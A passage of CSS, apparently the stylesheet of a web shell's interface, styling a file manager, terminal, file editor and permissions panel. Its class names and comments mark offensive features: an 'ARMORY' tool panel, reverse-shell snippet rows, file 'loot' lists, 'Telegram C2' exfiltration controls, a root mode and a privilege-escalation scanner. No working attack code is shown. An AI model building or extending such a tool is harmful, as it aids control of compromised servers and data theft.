            border: 1px solid var(--border); box-shadow: 0 8px 24px rgba(0, 0, 0, 0.4);
        }
        .card-full { grid-column: 1 / -1; }
        .card-title { color: var(--primary); margin-bottom: 18px; display: flex; align-items: center; gap: 10px; font-size: 1.25rem; font-weight: 600; }
        .path-container { display: flex; align-items: center; gap: 12px; margin-bottom: 14px; flex-wrap: wrap; }
        .current-path {
            background: var(--gray); padding: 11px 14px; border-radius: 6px; flex-grow: 1;
            min-width: 260px; border: 1px solid var(--border);
            font-family: 'Courier New', monospace; font-size: 0.9rem;
            overflow-x: auto; white-space: nowrap;
        }
        .breadcrumb { display: flex; flex-wrap: wrap; gap: 4px; margin-top: 8px; }
        .breadcrumb a { color: var(--cyan); text-decoration: none; padding: 4px 8px; border-radius: 4px; font-size: 0.85rem; transition: background 0.2s; }
        .breadcrumb a:hover { background: rgba(0, 229, 255, 0.1); }
        .directory-grid {
            display: grid;
            grid-template-columns: repeat(auto-fill, minmax(200px, 1fr));
            gap: 14px;
            margin-top: 16px;
            max-height: 520px;
            overflow-y: auto;
            padding: 4px;
        }
        .directory-item {
            background: var(--gray); border-radius: 8px; padding: 16px 12px; text-align: center;
            cursor: pointer; transition: all 0.2s; border: 1px solid transparent;
            position: relative; overflow: visible; min-height: 100px;
        }
        .directory-item:hover { transform: translateY(-3px); border-color: var(--primary); box-shadow: 0 4px 12px rgba(255, 0, 51, 0.15); }
        .directory-item.folder { color: var(--cyan); }
        .directory-item.file { color: var(--warning); }
        .directory-item i { font-size: 1.8rem; margin-bottom: 8px; display: block; }
        .directory-item .name { font-size: 0.82rem; word-break: break-all; line-height: 1.3; padding: 0 4px; }
        .directory-item.file:hover::after {
            content: "Click to view"; position: absolute; bottom: -22px; left: 50%;
            transform: translateX(-50%); font-size: 0.65rem; color: var(--muted); white-space: nowrap;
        }
        .directory-select { display: flex; gap: 10px; flex-wrap: wrap; margin-top: 14px; }
        select, input[type="text"], button {
            padding: 11px 14px; border-radius: 6px; border: none;
            background: var(--gray); color: var(--text); font-size: 0.95rem; outline: none;
        }
        select { flex-grow: 1; min-width: 220px; border: 1px solid var(--border); }
        input[type="text"] { flex-grow: 1; min-width: 220px; border: 1px solid var(--border); }
        input[type="text"]:focus { border-color: var(--primary); }
        button {
            background: linear-gradient(90deg, var(--primary), var(--primary-dim));
            color: #fff; cursor: pointer; font-weight: 600;
            border: 1px solid rgba(255, 0, 51, 0.4); transition: all 0.2s;
        }
        button:hover { transform: translateY(-1px); box-shadow: 0 4px 14px rgba(255, 0, 51, 0.3); }
        .command-section { display: flex; gap: 10px; flex-wrap: wrap; margin-top: 14px; }
        .output-container { margin-top: 16px; position: relative; }
        .terminal-header { display: flex; justify-content: space-between; align-items: center; margin-bottom: 8px; }
        .terminal-header h3 { font-size: 1rem; color: var(--muted); }
        .controls { display: flex; gap: 8px; }
        .btn-small { padding: 6px 12px; font-size: 0.8rem; background: var(--gray); border: 1px solid var(--border); }
        .btn-small:hover { border-color: var(--primary); color: var(--primary); background: var(--gray); box-shadow: none; transform: none; }
        textarea {
            width: 100%; min-height: 280px; background: #080808; color: var(--success);
            padding: 16px; border-radius: 6px; border: 1px solid var(--border);
            font-family: 'Courier New', monospace; font-size: 0.9rem;
            resize: vertical; white-space: pre; overflow-x: auto; line-height: 1.45;
        }
        .status-bar {
            display: flex; justify-content: space-between; background: rgba(0, 0, 0, 0.45);
            padding: 10px 14px; border-radius: 6px; margin-top: 12px;
            font-size: 0.85rem; border: 1px solid var(--border); flex-wrap: wrap; gap: 10px;
        }
        .connection-indicator { display: flex; align-items: center; gap: 8px; }
        .indicator { width: 9px; height: 9px; border-radius: 50%; background: var(--success); box-shadow: 0 0 8px var(--success); }
        .system-info { display: flex; gap: 18px; flex-wrap: wrap; }
        .info-item { display: flex; align-items: center; gap: 6px; color: var(--muted); }
        .progress-container { margin-top: 12px; }
        .progress-bar { height: 8px; background: #222; border-radius: 4px; overflow: hidden; margin-top: 6px; }
        .progress-fill { height: 100%; border-radius: 4px; }
        .stat-grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(260px, 1fr)); gap: 14px; }
        .stat-card { background: rgba(20, 20, 20, 0.7); border: 1px solid var(--border); border-radius: 8px; padding: 16px; }
        .stat-card h3 { font-size: 0.95rem; color: var(--muted); margin-bottom: 10px; display: flex; align-items: center; gap: 8px; }
        .stat-value { font-size: 1.6rem; font-weight: 700; color: var(--cyan); }
        .stat-value.sm-val { font-size: 1.05rem; line-height: 1.3; word-break: break-word; }

        /* ===== File Viewer Modal ===== */
        .modal-overlay {
            display: none; position: fixed; inset: 0; background: rgba(0, 0, 0, 0.85);
            backdrop-filter: blur(4px); z-index: 9999; align-items: center;
            justify-content: center; padding: 24px; animation: fadeIn 0.2s ease-out;
        }
        .modal-overlay.active { display: flex; }
        @keyframes fadeIn { from { opacity: 0; } to { opacity: 1; } }
        .modal-box {
            background: var(--card); border: 1px solid var(--primary); border-radius: 12px;
            width: 100%; max-width: 900px; height: 80vh; display: flex; flex-direction: column;
            box-shadow: 0 0 60px rgba(255, 0, 51, 0.25); animation: slideUp 0.25s ease-out;
        }
        @keyframes slideUp { from { transform: translateY(30px); opacity: 0; } to { transform: translateY(0); opacity: 1; } }
        .modal-header { padding: 16px 22px; border-bottom: 1px solid var(--border); display: flex; justify-content: space-between; align-items: center; gap: 16px; flex-shrink: 0; }
        .modal-title-group { display: flex; align-items: center; gap: 12px; min-width: 0; }
        .modal-title-group i { color: var(--primary); font-size: 1.1rem; }
        .modal-file-name { font-weight: 600; color: var(--text); font-size: 1rem; word-break: break-all; }
        .modal-meta { display: flex; gap: 12px; margin-left: auto; font-size: 0.75rem; color: var(--muted); white-space: nowrap; }
        .modal-actions { display: flex; gap: 8px; flex-shrink: 0; }
        .modal-body { flex-grow: 1; overflow: hidden; display: flex; flex-direction: column; }
        .modal-content-area {
            margin: 0; padding: 20px 22px; overflow: auto; flex-grow: 1;
            font-family: 'Courier New', monospace; font-size: 0.85rem; line-height: 1.55;
            color: var(--success); background: #080808; white-space: pre-wrap; word-break: break-word;
        }
        .modal-footer { padding: 12px 22px; border-top: 1px solid var(--border); display: flex; justify-content: space-between; align-items: center; font-size: 0.75rem; color: var(--muted); flex-shrink: 0; }
        .close-modal {
            background: transparent !important; border: 1px solid var(--border) !important;
            color: var(--muted) !important; padding: 6px 12px !important; font-size: 0.85rem !important;
        }
        .close-modal:hover { border-color: var(--primary) !important; color: var(--primary) !important; box-shadow: none !important; transform: none !important; }

        /* ===== Edit Mode ===== */
        .edit-toolbar {
            display: flex; justify-content: space-between; align-items: center; padding: 10px 22px;
            background: rgba(255, 171, 0, 0.08); border-bottom: 1px solid rgba(255, 171, 0, 0.3);
            color: var(--warning); font-size: 0.8rem; letter-spacing: 1px; flex-shrink: 0; gap: 12px; flex-wrap: wrap;
        }
        .edit-form { display: none; flex-direction: column; flex-grow: 1; overflow: hidden; }
        #editTextarea {
            flex-grow: 1 !important; resize: none; width: 100%; border-radius: 0; border: none;
            outline: none; font-family: 'Courier New', monospace; font-size: 0.85rem; line-height: 1.55;
            padding: 20px 22px; background: #000; color: #fff; white-space: pre; overflow: auto; tab-size: 4;
        }
        .edit-actions { display: flex; gap: 10px; padding: 12px 22px; background: rgba(255, 171, 0, 0.05); border-top: 1px solid var(--border); justify-content: flex-end; flex-shrink: 0; }
        .btn-save { background: linear-gradient(90deg, #00c853, #009624) !important; border-color: rgba(0, 200, 83, 0.5) !important; padding: 9px 18px !important; font-size: 0.85rem !important; }
        .btn-cancel { background: var(--gray) !important; border: 1px solid var(--border) !important; color: var(--text) !important; padding: 9px 18px !important; font-size: 0.85rem !important; }

        /* ===== Status Flash ===== */
        .status-flash { padding: 10px 22px; font-size: 0.85rem; display: flex; align-items: center; gap: 10px; flex-shrink: 0; }
        .status-success { background: rgba(0, 230, 118, 0.1); color: var(--success); border-bottom: 1px solid rgba(0, 230, 118, 0.3); }
        .status-error { background: rgba(255, 0, 51, 0.12); color: var(--accent); border-bottom: 1px solid rgba(255, 0, 51, 0.35); }

        /* ===== Permissions Panel ===== */
        .perm-panel { padding: 16px 22px; border-bottom: 1px solid var(--border); background: rgba(0, 229, 255, 0.03); flex-shrink: 0; max-height: 260px; overflow-y: auto; }
        .perm-panel h4 { color: var(--cyan); font-size: 0.9rem; margin-bottom: 12px; display: flex; align-items: center; gap: 8px; }
        .perm-grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(180px, 1fr)); gap: 8px 18px; margin-bottom: 14px; }
        .perm-item { display: flex; justify-content: space-between; font-size: 0.78rem; padding: 6px 10px; background: var(--gray); border-radius: 4px; border: 1px solid var(--border); }
        .perm-item .k { color: var(--muted); }
        .perm-item .v { color: var(--cyan); font-family: monospace; word-break: break-all; }
        .perm-item .v.yes { color: var(--success); }
        .perm-item .v.no { color: var(--accent); }
        .perm-form { display: flex; gap: 10px; align-items: center; flex-wrap: wrap; margin-top: 4px; }
        .perm-form label { font-size: 0.8rem; color: var(--muted); }
        .perm-form input[type="text"] { width: 90px; min-width: unset; flex-grow: 0; padding: 7px 10px; font-family: monospace; text-align: center; }
        .btn-chmod { padding: 7px 14px !important; font-size: 0.8rem !important; background: linear-gradient(90deg, #00838f, #006064) !important; border-color: rgba(0, 229, 255, 0.4) !important; }
        footer { text-align: center; padding: 18px; color: #555; font-size: 0.8rem; margin-top: 10px; }

        /* ===== Flash Bar ===== */
        .flash-bar { display: flex; align-items: center; gap: 12px; padding: 12px 18px; border-radius: 8px; margin-bottom: 14px; font-size: 0.9rem; }
        .flash-bar button { margin-left: auto; background: transparent !important; border: none !important; color: inherit !important; font-size: 1.1rem; cursor: pointer; padding: 0 6px; box-shadow: none !important; transform: none !important; }
        .flash-success { background: rgba(0, 230, 118, 0.12); border: 1px solid rgba(0,230,118,.35); color: var(--success); }
        .flash-error   { background: rgba(255, 0, 51, 0.14); border: 1px solid rgba(255,0,51,.4); color: var(--accent); }

        /* ===== File Manager Toolbar ===== */
        .fm-toolbar { display: flex; gap: 10px; flex-wrap: wrap; margin-bottom: 6px; }
        .fm-upload { display: flex; }
        .fm-btn {
            display: inline-flex; align-items: center; gap: 8px; padding: 9px 16px;
            font-size: 0.85rem; background: var(--gray); color: var(--text);
            border: 1px solid var(--border); border-radius: 6px; cursor: pointer; transition: all .2s;
        }
        .fm-btn:hover { border-color: var(--primary); color: var(--primary); transform: translateY(-1px); }

        /* ===== Directory item metadata ===== */
        .fmeta { font-size: 0.68rem; color: var(--muted); margin-top: 4px; white-space: nowrap; overflow: hidden; text-overflow: ellipsis; padding: 0 4px; }
        .item-actions {
            display: flex; gap: 6px; justify-content: center; position: absolute; top: 6px; right: 6px;
            background: rgba(10, 10, 10, 0.94); border: 1px solid var(--border); border-radius: 20px; padding: 5px 10px;
            opacity: 0; pointer-events: none; transition: opacity .15s; z-index: 50;
            box-shadow: 0 4px 14px rgba(0,0,0,.6); white-space: nowrap;
        }
        .directory-item:hover .item-actions, .item-actions:focus-within { opacity: 1; pointer-events: auto; }
        .ia-btn { cursor: pointer; font-size: 0.8rem; color: var(--muted); transition: color .15s, transform .15s; padding: 2px; }
        .ia-btn:hover { color: var(--cyan); transform: scale(1.2); }
        .ia-danger:hover { color: var(--primary); }

        /* ===== Modal file ops ===== */
        .modal-fileops { display: flex; gap: 8px; align-items: center; padding: 8px 22px; border-bottom: 1px solid var(--border); background: rgba(0,0,0,.25); flex-wrap: wrap; flex-shrink: 0; }
        .mfo-label { font-size: .75rem; color: var(--muted); letter-spacing: 1px; }
        .modal-fileops .btn-small { padding: 5px 10px; font-size: .72rem; }
        .ia-danger-bg { background: rgba(255,0,51,.15) !important; border-color: rgba(255,0,51,.4) !important; color: var(--accent) !important; }
        .modal-img-wrap { flex-grow: 1; display: flex; align-items: center; justify-content: center; background: repeating-conic-gradient(#111 0% 25%, #181818 0% 50%) 0 / 24px 24px; padding: 20px; min-height: 200px; }
        #modalImg { max-width: 100%; max-height: 100%; object-fit: contain; border-radius: 4px; }

        /* ===== System Info tabs ===== */
        .si-tabs { display: flex; gap: 8px; flex-wrap: wrap; margin-bottom: 14px; }
        .tab-btn { background: var(--gray) !important; border: 1px solid var(--border) !important; color: var(--muted) !important; padding: 8px 14px !important; font-size: .82rem !important; border-radius: 6px; }
        .tab-btn.tab-active { border-color: var(--primary) !important; color: var(--primary) !important; background: rgba(255,0,51,.08) !important; }
        .tab-pane.hidden { display: none; }
        .si-pre {
            background: #080808; border: 1px solid var(--border); border-radius: 6px; padding: 14px 16px;
            font-family: 'Courier New', monospace; font-size: .78rem; line-height: 1.6; color: var(--success);
            overflow-x: auto; max-height: 420px; overflow-y: auto; white-space: pre; margin: 0;
        }
        .si-table { width: 100%; border-collapse: collapse; background: #080808; border: 1px solid var(--border); border-radius: 6px; max-height: 420px; display: block; overflow-y: auto; }
        .si-table td { padding: 5px 12px; font-family: 'Courier New', monospace; font-size: .75rem; color: var(--text); border-bottom: 1px solid #161616; white-space: pre; }
        .si-table tr:hover td { background: rgba(0,229,255,.04); color: var(--cyan); }
        .si-grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(280px, 1fr)); gap: 8px; }

        @media (max-width: 768px) {
            .logo { font-size: 2.2rem; letter-spacing: 4px; }
            .path-container, .directory-select, .command-section { flex-direction: column; }
            select, input[type="text"], button { width: 100%; }
            .card { padding: 16px; }
            .modal-box { height: 90vh; max-width: 100%; }
            .modal-header { flex-direction: column; align-items: stretch; }
            .modal-title-group { flex-wrap: wrap; }
            .modal-meta { margin-left: 0; margin-top: 8px; }
            .modal-actions { justify-content: flex-end; margin-top: 8px; }
            .fm-controls { flex-direction: column; align-items: stretch; }
            .selbar { border-radius: 14px; }
        }

        /* ===== FM controls row ===== */
        .fm-controls { display: flex; align-items: center; gap: 10px; flex-wrap: wrap; margin: 12px 0 4px; }
        .search-wrap { display: flex; align-items: center; gap: 8px; background: var(--gray); border: 1px solid var(--border); border-radius: 6px; padding: 0 12px; flex-grow: 1; min-width: 200px; max-width: 340px; }
        .search-wrap i { color: var(--muted); font-size: .8rem; }
        .search-wrap input { background: transparent !important; border: none !important; outline: none; padding: 9px 0; width: 100%; color: var(--text); font-size: .85rem; }
        .ctl-label { font-size: .78rem; color: var(--muted); }
        .sort-btn { text-decoration: none; font-size: .8rem; padding: 6px 10px; border-radius: 5px; border: 1px solid var(--border); background: var(--gray); color: var(--muted); transition: .15s; }
        .sort-btn:hover { color: var(--cyan); border-color: var(--cyan); }
        .sort-active { color: var(--primary) !important; border-color: var(--primary) !important; background: rgba(255,0,51,.08) !important; }
        .item-count { font-size: .78rem; color: var(--muted); white-space: nowrap; }

        /* ===== Selection ===== */
        .selbox { position: absolute; top: 6px; left: 6px; z-index: 5; }
        .itemCheck { width: 16px; height: 16px; accent-color: #ff0033; cursor: pointer; }
        .directory-item.sel { border-color: var(--primary) !important; background: rgba(255,0,51,.07) !important; }

        /* ===== Thumbnails ===== */
        .tile-click { cursor: pointer; width: 100%; display: flex; flex-direction: column; align-items: center; gap: 8px; }
        .thumb { width: 64px; height: 48px; object-fit: cover; border-radius: 4px; border: 1px solid var(--border); background: #000; }
        .dsz-link { color: var(--cyan); text-decoration: none; font-size: .65rem; }
        .dsz-link:hover { text-decoration: underline; }
        .lperms { display: none; font-family: monospace; font-size: .72rem; color: var(--muted); }

        /* ===== Pager ===== */
        .pager { display: flex; align-items: center; justify-content: center; gap: 10px; margin-top: 14px; }
        .pager a { color: var(--cyan); text-decoration: none; border: 1px solid var(--border); border-radius: 5px; padding: 4px 10px; background: var(--gray); }
        .pager a:hover { border-color: var(--primary); color: var(--primary); }
        .pg-info { color: var(--muted); font-size: .78rem; }

        /* ===== Selection bar ===== */
        .selbar { position: fixed; left: 50%; transform: translateX(-50%); bottom: 26px; z-index: 9000; display: flex; gap: 10px; align-items: center; background: rgba(10,10,10,.97); border: 1px solid var(--primary); border-radius: 30px; padding: 10px 18px; box-shadow: 0 6px 24px rgba(255,0,51,.25); flex-wrap: wrap; max-width: 92vw; justify-content: center; }
        .selbar strong { color: var(--primary); }

        /* ===== Dupes panel ===== */
        .dupes-panel { border: 1px solid var(--border); border-radius: 8px; margin-top: 12px; background: #0b0b0b; overflow: hidden; }
        .dp-head { display: flex; justify-content: space-between; align-items: center; padding: 10px 14px; border-bottom: 1px solid var(--border); color: var(--cyan); font-size: .85rem; }
        .dp-body { padding: 12px 14px; max-height: 260px; overflow-y: auto; font-size: .78rem; color: var(--text); }
        .dp-sum { color: var(--warning); margin-bottom: 8px; }
        .dp-group { border-left: 2px solid var(--primary); padding: 6px 0 6px 12px; margin-bottom: 10px; }
        .dp-gname { color: var(--accent); margin-bottom: 4px; }
        .dp-path { font-family: monospace; color: var(--muted); word-break: break-all; }
        /* ===== List view mode ===== */
        .directory-grid.list-mode { display: flex; flex-direction: column; gap: 4px; }
        .directory-grid.list-mode .directory-item { display: flex; flex-direction: row; align-items: center; text-align: left; padding: 7px 12px; gap: 12px; }
        .directory-grid.list-mode .selbox { position: static; }
        .directory-grid.list-mode .tile-click { flex-direction: row; flex-grow: 1; align-items: center; gap: 10px; width: auto; }
        .directory-grid.list-mode .thumb { width: 36px; height: 28px; }
        .directory-grid.list-mode .tile-ic { margin-bottom: 0; }
        .directory-grid.list-mode .fmeta { margin-top: 0; white-space: nowrap; }
        .directory-grid.list-mode .lperms { display: block; min-width: 56px; }
        .directory-grid.list-mode .item-actions { position: static; transform: none; opacity: 1; pointer-events: auto; border: none; background: transparent; box-shadow: none; padding: 0; }

        /* ===== Fullscreen explorer ===== */
        .card.fs-mode { position: fixed; inset: 12px; z-index: 9500; margin: 0; overflow: auto; box-shadow: 0 0 80px rgba(255,0,51,.35); }

        /* ===== Dropzone ===== */
        .directory-grid.dropzone-on { outline: 2px dashed var(--primary); outline-offset: -6px; background: rgba(255,0,51,.05); }

        /* ===== Locked folders ===== */
        .directory-item.locked { opacity: .45; }
        .lock-badge { color: var(--accent); font-size: .75rem; margin-top: -4px; }

        /* ===== ARMORY ===== */
        .arm-panel { background: var(--darker); border: 1px solid var(--border); border-radius: 12px; width: min(1200px, 95vw); max-height: 92vh; display: flex; flex-direction: column; box-shadow: 0 0 60px rgba(255,0,51,.15); overflow: hidden; }
        .arm-head { display: flex; justify-content: space-between; align-items: center; padding: 12px 20px; border-bottom: 1px solid var(--border); background: linear-gradient(90deg, rgba(255,0,51,.08), transparent); flex-shrink: 0; }
        .arm-title { font-size: 1.05rem; font-weight: 700; letter-spacing: 3px; color: var(--primary); }
        .arm-title .arm-ver { font-size: .58rem; background: rgba(255,0,51,.15); border: 1px solid var(--primary); color: var(--primary); padding: 2px 8px; border-radius: 10px; letter-spacing: 1px; vertical-align: middle; margin-left: 8px; }
        .arm-close { background: transparent; border: 1px solid var(--border); color: var(--muted); width: 32px; height: 32px; border-radius: 6px; cursor: pointer; }
        .arm-close:hover { border-color: var(--primary); color: var(--primary); }
        .arm-body { display: flex; flex: 1; overflow: hidden; min-height: 0; }
        .arm-sidebar { width: 185px; border-right: 1px solid var(--border); padding: 12px 8px; display: flex; flex-direction: column; gap: 4px; flex-shrink: 0; overflow-y: auto; }
        .arm-cat { display: flex; align-items: center; gap: 10px; background: transparent; border: 1px solid transparent; color: var(--muted); padding: 10px 12px; border-radius: 8px; cursor: pointer; font-size: .75rem; letter-spacing: 1px; font-weight: 600; text-align: left; font-family: inherit; }
        .arm-cat:hover { color: var(--text); background: var(--gray); }
        .arm-cat-active { color: var(--primary) !important; background: rgba(255,0,51,.08) !important; border-color: rgba(255,0,51,.4) !important; }
        .arm-main { flex: 1; padding: 16px; overflow-y: auto; min-width: 0; }
        .arm-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(205px, 1fr)); gap: 12px; }
        .arm-card { background: var(--card); border: 1px solid var(--border); border-radius: 10px; padding: 16px; cursor: pointer; transition: all .15s; }
        .arm-card:hover { border-color: var(--primary); transform: translateY(-2px); box-shadow: 0 4px 20px rgba(255,0,51,.1); }
        .arm-card-ic { color: var(--primary); font-size: 1.25rem; margin-bottom: 10px; }
        .arm-card-name { color: var(--text); font-size: .82rem; font-weight: 700; margin-bottom: 6px; }
        .arm-card-desc { color: var(--muted); font-size: .66rem; line-height: 1.45; }
        .arm-danger-chip { font-size: .52rem; color: var(--warning); border: 1px solid var(--warning); padding: 1px 5px; border-radius: 8px; vertical-align: middle; }
        .arm-tool-title { color: var(--primary); font-size: .95rem; font-weight: 700; margin: 12px 0 4px; letter-spacing: 1px; }
        .arm-tool-desc { color: var(--muted); font-size: .7rem; margin-bottom: 14px; }
        .arm-form { display: grid; grid-template-columns: repeat(auto-fill, minmax(215px, 1fr)); gap: 10px; margin-bottom: 14px; }
        .arm-field { display: flex; flex-direction: column; gap: 4px; }
        .arm-field span { font-size: .62rem; color: var(--muted); letter-spacing: .5px; text-transform: uppercase; }
        .arm-field input, .arm-field select, .arm-field textarea { background: var(--dark); border: 1px solid var(--border); color: var(--text); padding: 8px 10px; border-radius: 6px; font-size: .78rem; font-family: inherit; width: 100%; }
        .arm-field textarea { font-family: 'Courier New', monospace; resize: vertical; }
        .arm-field input:focus, .arm-field select:focus, .arm-field textarea:focus { outline: none; border-color: var(--primary); }
        .arm-field-full { grid-column: 1 / -1; }
        .arm-check { display: flex; align-items: center; gap: 8px; color: var(--text); font-size: .72rem; padding-top: 20px; }
        .arm-check input { accent-color: #ff0033; }
        .arm-confirm { border: 1px solid var(--warning); background: rgba(255,171,0,.06); border-radius: 8px; padding: 12px 14px; margin: 10px 0; }
        .arm-confirm-title { color: var(--warning); font-size: .78rem; font-weight: 700; letter-spacing: 1px; margin-bottom: 8px; }
        .arm-det-k { color: var(--primary); font-weight: 600; }
        #armConfirmDetails div { font-size: .7rem; color: var(--text); margin-bottom: 4px; font-family: 'Courier New', monospace; word-break: break-all; }
        .arm-confirm-go { background: linear-gradient(90deg, #ff0033, #cc0029); border: none; color: #fff; padding: 8px 18px; border-radius: 6px; font-weight: 700; cursor: pointer; font-size: .72rem; letter-spacing: 1px; margin-top: 8px; }
        .arm-run-btn { background: linear-gradient(90deg, var(--primary), var(--primary-dim)); border: none; color: #fff; padding: 10px 30px; border-radius: 6px; font-weight: 700; cursor: pointer; letter-spacing: 2px; font-size: .78rem; font-family: inherit; }
        .arm-run-btn:hover { box-shadow: 0 0 20px rgba(255,0,51,.35); }
        .arm-output { background: #0b0b0b; border: 1px solid var(--border); border-radius: 8px; padding: 14px; color: var(--success); font-size: .72rem; white-space: pre-wrap; word-break: break-all; max-height: 42vh; overflow-y: auto; margin-top: 12px; font-family: 'Courier New', monospace; }
        .arm-rs-row { display: flex; align-items: center; gap: 8px; background: #0b0b0b; border: 1px solid var(--border); border-radius: 6px; padding: 8px 12px; margin-bottom: 8px; flex-wrap: wrap; }
        .arm-rs-name { color: var(--cyan); font-size: .68rem; font-weight: 700; min-width: 95px; }
        .arm-rs-code { color: var(--text); font-size: .65rem; font-family: 'Courier New', monospace; flex: 1; word-break: break-all; min-width: 200px; }
        .arm-rs-copy { background: transparent; border: 1px solid var(--border); color: var(--muted); padding: 4px 10px; border-radius: 4px; cursor: pointer; font-size: .6rem; font-family: inherit; }
        .arm-rs-copy:hover { border-color: var(--primary); color: var(--primary); }
        .arm-back-btn { background: transparent; border: 1px solid var(--border); color: var(--muted); padding: 5px 12px; border-radius: 6px; cursor: pointer; font-size: .72rem; font-family: inherit; }
        .arm-back-btn:hover { border-color: var(--primary); color: var(--primary); }
        /* ===== ARMORY v2: file loot rows ===== */
        .arm-loot-head { color: var(--warning); font-weight: 700; font-size: .72rem; letter-spacing: 1px; margin: 10px 0 6px; }
        .arm-loot-path { color: var(--cyan); font-size: .66rem; font-family: 'Courier New', monospace; word-break: break-all; flex: 1; min-width: 160px; }
        .arm-loot-path-locked { color: var(--warning); }
        .arm-loot-size { color: #666; font-size: .6rem; }

        /* ===== MOBILE RESPONSIVE (whole shell) ===== */
        @media (max-width: 768px) {
            .arm-panel { width: 100vw; height: 100vh; max-height: 100vh; border-radius: 0; }
            .arm-head { padding: 10px 12px; }
            .arm-title { font-size: .85rem; letter-spacing: 2px; }
            .arm-title .arm-ver { display: none; }
            .arm-body { flex-direction: column; }
            .arm-sidebar { width: 100%; flex-direction: row; overflow-x: auto; border-right: none; border-bottom: 1px solid var(--border); padding: 6px; flex-shrink: 0; }
            .arm-cat { flex-shrink: 0; white-space: nowrap; padding: 8px 10px; font-size: .65rem; }
            .arm-main { padding: 10px; }
            .arm-grid { grid-template-columns: 1fr; }
            .arm-form { grid-template-columns: 1fr; }
            .arm-output { max-height: 32vh; font-size: .6rem; padding: 10px; }
            .arm-rs-row { flex-direction: column; align-items: stretch; gap: 6px; }
            .arm-rs-name { min-width: 0; }
            .arm-rs-code { min-width: 0; }
            .arm-confirm-go { width: 100%; }
            .arm-run-btn { width: 100%; }
            .container { padding: 8px !important; }
            .fm-btn { padding: 6px 10px; font-size: .62rem; }
            .btn-small { padding: 5px 9px; font-size: .62rem; }
            .terminal-pane { font-size: .68rem; }
            .terminal-toolbar { flex-wrap: wrap; gap: 6px; }
            .selbar { flex-wrap: wrap; gap: 6px; }
            .modal-box { height: 92vh; max-width: 100%; }
        }
        @media (max-width: 480px) {
            .arm-card { padding: 12px; }
            .arm-card-name { font-size: .75rem; }
            .arm-field input, .arm-field select, .arm-field textarea { font-size: .72rem; }
            .logo { font-size: 1.8rem !important; }
        }

        /* ===== ARMORY v3: Telegram C2 ===== */
        .tg-btnrow { display: flex; gap: 8px; flex-wrap: wrap; grid-column: 1 / -1; margin: 4px 0; }
        .tg-btn { background: transparent; border: 1px solid var(--border); color: var(--text); padding: 8px 14px; border-radius: 6px; cursor: pointer; font-size: .68rem; font-weight: 700; letter-spacing: 1px; font-family: inherit; }
        .tg-btn:hover { border-color: #229ED9; color: #229ED9; }
        .tg-btn-danger { border-color: var(--primary); color: var(--primary); }
        .tg-btn-danger:hover { background: rgba(255,0,51,.08); }
        #tgItems { grid-column: 1 / -1; display: grid; grid-template-columns: repeat(auto-fill, minmax(235px, 1fr)); gap: 2px; background: var(--gray); border: 1px solid var(--border); border-radius: 8px; padding: 10px; margin-top: 6px; }
        #tgItems label { display: flex; align-items: center; gap: 8px; font-size: .68rem; color: var(--text); padding: 5px 4px; cursor: pointer; }
        #tgItems input { accent-color: #229ED9; }
        .tg-dbcfg { grid-column: 1 / -1; display: grid; grid-template-columns: repeat(auto-fill, minmax(160px, 1fr)); gap: 8px; margin-top: 6px; }
        .tg-dbcfg input { background: var(--dark); border: 1px solid var(--border); color: var(--text); padding: 7px 9px; border-radius: 6px; font-size: .72rem; font-family: inherit; width: 100%; }
        .tg-dbcfg input:focus { outline: none; border-color: #229ED9; }

        /* ===== ARMORY v4: TG chips + loot ===== */
        .tg-sec { grid-column: 1 / -1; color: #229ED9; font-size: .68rem; font-weight: 700; letter-spacing: 1px; margin-top: 8px; }
        .tg-chiplbl { grid-column: 1 / -1; color: var(--primary); font-size: .62rem; font-weight: 700; letter-spacing: 1px; margin: 6px 0 2px; }
        #tgSqlChips { grid-column: 1 / -1; display: flex; flex-wrap: wrap; gap: 5px; }
        .tg-chip { background: rgba(34,158,217,.1); border: 1px solid #229ED9; color: #229ED9; padding: 4px 10px; border-radius: 20px; cursor: pointer; font-size: .64rem; font-family: 'Cascadia Code', monospace; }
        .tg-chip:hover { background: rgba(34,158,217,.25); }
        .tg-chip-t { border-color: #7ee787; color: #7ee787; background: rgba(126,231,135,.08); cursor: pointer; }
        .tg-chip-t:hover { background: rgba(126,231,135,.2); }
        .tg-tbl-chk { accent-color: #7ee787; margin-right: 3px; cursor: pointer; }
        #tgLoot { grid-column: 1 / -1; display: grid; gap: 2px; background: var(--gray); border: 1px solid var(--border); border-radius: 8px; padding: 10px; margin-top: 6px; max-height: 260px; overflow-y: auto; }
        #tgLoot label { display: flex; align-items: center; gap: 8px; font-size: .64rem; padding: 4px; cursor: pointer; }
        #tgLoot input { accent-color: #229ED9; }
        .tg-loot-p { font-family: 'Cascadia Code', monospace; word-break: break-all; }
        .tg-loot-s { color: #777; white-space: nowrap; margin-left: auto; }
        .tg-loot-lock .tg-loot-p { color: #ffa500; }
        .tg-loot[disabled] { opacity: .4; }
        .tg-empty { color: #777; font-size: .68rem; padding: 8px; }

        /* ===== Root Mode ===== */
        .fm-btn-root { border-color: var(--success) !important; color: var(--success) !important; animation: rootPulse 2s infinite; }
        @keyframes rootPulse { 0%, 100% { box-shadow: 0 0 0 rgba(0,255,135,0); } 50% { box-shadow: 0 0 12px rgba(0,255,135,.35); } }
        .root-chip { color: var(--success); font-weight: 700; letter-spacing: 1px; }
        .root-modal-box { max-width: 440px; height: auto !important; max-height: none !important; }
        #rootPw { width: 100%; background: #111; border: 1px solid var(--border); border-radius: 6px; color: var(--text); padding: 10px 12px; outline: none; }
        #rootPw:focus { border-color: var(--success); }

        /* ===== PRIVESC SCANNER ===== */
        .pv-section { margin-bottom: 16px; border: 1px solid var(--border); border-radius: 8px; overflow: hidden; }
        .pv-head { display: flex; justify-content: space-between; align-items: center; padding: 10px 14px; background: rgba(0,0,0,.35); border-bottom: 1px solid var(--border); font-size: .85rem; font-weight: 600; }
        .pv-badge { font-size: .68rem; padding: 3px 10px; border-radius: 10px; font-weight: normal; white-space: nowrap; }
        .pv-badge.red { background: rgba(255,0,51,.15); color: var(--primary); border: 1px solid rgba(255,0,51,.35); }
        .pv-badge.yellow { background: rgba(255,171,0,.15); color: var(--warning); border: 1px solid rgba(255,171,0,.35); }
        .pv-badge.green { background: rgba(0,230,118,.1); color: var(--success); border: 1px solid rgba(0,230,118,.25); }
        .pv-badge.gray { background: rgba(136,136,136,.1); color: var(--muted); border: 1px solid rgba(136,136,136,.2); }
